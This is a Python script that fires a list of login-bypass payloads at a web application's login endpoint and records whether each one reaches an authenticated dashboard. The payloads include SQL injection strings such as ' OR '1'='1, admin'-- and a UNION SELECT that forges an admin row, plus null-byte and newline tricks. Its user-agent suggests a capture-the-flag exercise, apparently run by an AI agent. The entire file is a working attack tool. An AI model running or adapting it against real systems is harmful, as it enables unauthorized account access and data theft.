#!/usr/bin/env python3
import argparse
import json
import re
import time
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar


def get(opener, url, timeout=10):
    req = urllib.request.Request(url, headers={"User-Agent": "codex-ctf-login-semantic/1.0"})
    started = time.time()
    try:
        with opener.open(req, timeout=timeout) as r:
            raw = r.read()
            return {
                "status": r.status,
                "url": r.geturl(),
                "headers": dict(r.headers.items()),
                "elapsed_ms": int((time.time() - started) * 1000),
                "body": raw[:30000].decode("utf-8", "replace"),
            }
    except urllib.error.HTTPError as e:
        raw = e.read()
        return {
            "status": e.code,
            "url": url,
            "headers": dict(e.headers.items()),
            "elapsed_ms": int((time.time() - started) * 1000),
            "body": raw[:30000].decode("utf-8", "replace"),
        }
    except Exception as e:
        return {"error": type(e).__name__, "message": str(e), "elapsed_ms": int((time.time() - started) * 1000)}


def cookies(cj):
    return [f"{c.name}={c.value}" for c in cj]


def error_text(body):
    m = re.search(r'<p class="error">(.*?)</p>', body, re.S)
    return re.sub(r"\s+", " ", m.group(1)).strip() if m else ""


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--out", default="live_login_semantic_probe.json")
    args = ap.parse_args()
    base = args.base if args.base.endswith("/") else args.base + "/"
    payloads = [
        ("reader", ""),
        ("reader", " "),
        ("reader", "0"),
        ("reader", "null"),
        ("reader", "undefined"),
        ("reader", "' OR '1'='1"),
        ("reader", "\" OR \"1\"=\"1"),
        ("reader'--", "x"),
        ("reader')--", "x"),
        ("reader\n", "reader"),
        ("reader%00", "reader"),
        ("whale", ""),
        ("whale", " "),
        ("whale", "' OR '1'='1"),
        ("whale'--", "x"),
        ("admin'--", "x"),
        ("' OR 1=1--", "x"),
        ("' UNION SELECT 1,'whale','admin','x'--", "x"),
    ]
    transcript = []
    for username, password in payloads:
        cj = CookieJar()
        opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPRedirectHandler())
        q = urllib.parse.urlencode({"username": username, "password": password})
        login = get(opener, urllib.parse.urljoin(base, "login?" + q))
        dash = get(opener, urllib.parse.urljoin(base, "dashboard"))
        auth = "realtime" in dash.get("body", "").lower() or "logout" in dash.get("body", "").lower() or "token" in dash.get("body", "").lower()
        rec = {
            "username": username,
            "password": password,
            "login_status": login.get("status", login.get("error")),
            "login_final_url": login.get("url"),
            "login_error": error_text(login.get("body", "")),
            "dashboard_status": dash.get("status", dash.get("error")),
            "dashboard_final_url": dash.get("url"),
            "cookies": cookies(cj),
            "auth_like": auth,
            "login": login,
            "dashboard": dash,
        }
        transcript.append(rec)
        print(f"{username!r}:{password!r} login={rec['login_status']} err={rec['login_error']!r} dash={rec['dashboard_status']} cookies={rec['cookies']} auth={auth}")
    with open(args.out, "w", encoding="utf-8") as f:
        json.dump({"base": base, "transcript": transcript}, f, indent=2, sort_keys=True)


if __name__ == "__main__":
    main()
